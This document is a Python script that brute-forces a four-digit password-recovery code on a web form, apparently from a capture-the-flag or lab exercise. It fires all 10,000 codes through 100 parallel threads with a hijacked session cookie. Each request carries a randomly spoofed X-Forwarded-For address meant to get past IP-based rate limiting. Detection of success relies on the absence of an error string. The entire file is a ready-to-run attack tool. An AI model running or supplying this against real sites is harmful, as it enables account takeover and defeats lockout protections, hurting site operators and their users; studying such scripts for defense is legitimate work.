
import requests
import random
from concurrent.futures import ThreadPoolExecutor, as_completed

#Configuration variables
ip_address = input("Enter your ip address")
port = input("Enter the port")
phpsessionid = input("Enter the session id")

#Base url for the form submission
url = input("Enter your url")

#  Common headers for the request(without X-Forwarded-For)
common_headers = {
    "Host": input("Enter the ip address : port"),
    "User-Agent": input("Enter the User Agent"),
    "Accept": input("Enter the accept parameter header"),
    "Accept-Language": "en-US, en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Content-Type": input("Enter the content Type"),
    "Origin": input("Enter the origing url"),
    "DNT": "1",
    "Connection": "Keep-alive",
    "Referer": input("Enter the referer url"),
    "Upgrade-Insecure-Requests": "1",
    "Priority": "u=0, i",
    "Cookie": input("Enter the cookie (PHPSESSIONID={sessionid})")
}

# Custom exception to exit all Threads Once the correct code is found
class CodeFoundException(Exception):
    pass

# Function to generate all possible 4-digit codes
def generate_codes():
    for i in range(10000):
        yield f"{i:04}" # Format the number as 4-digit strings e.g, "0001"

# Function to send a post request
def send_request(code):
    # Generate a random X-Forwarded-For IP address
    x_forwarded_for = f"{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}"

    # Add the X-Forwarded_for header to the request hearder
    headers = common_headers.copy()
    headers["X-Forwarded-For"] = x_forwarded_for

    # Data to be sent to the post Request
    data = {
        "recovery_code": code,
        "s": "106" # Replace this with the correct hidden field value if neccessary
    }
    try:
        # Send the post request with the new X-forwarded-for IP address
        response = requests.post(url, headers=headers, data=data, timeout=2)

        # Check if the recovery code is correct
        if "Invalid or expired recovery code!" not in response.text:
            print(f"Success! The correct code is: {code}")
            raise CodeFoundException
    except requests.RequestException:
        pass

    return False

# Function to run the request in parallel Threading
def run_bruteforce():
    try:
        # use the threadpoolexecutor to run multiple requests in parallel
        with ThreadPoolExecutor(max_workers=100) as executor: # Adjust max_workers as needed
            futures = {executor.submit(send_request, code): code for code in generate_codes()}

            for future in as_completed(futures):
                future.result() # Trigger the exception if the correct code is found
    except CodeFoundException:
        print("Correct code found, stopping execution.")
        executor.shutdown(wait=False)

if __name__ == "__main__":
    run_bruteforce()   
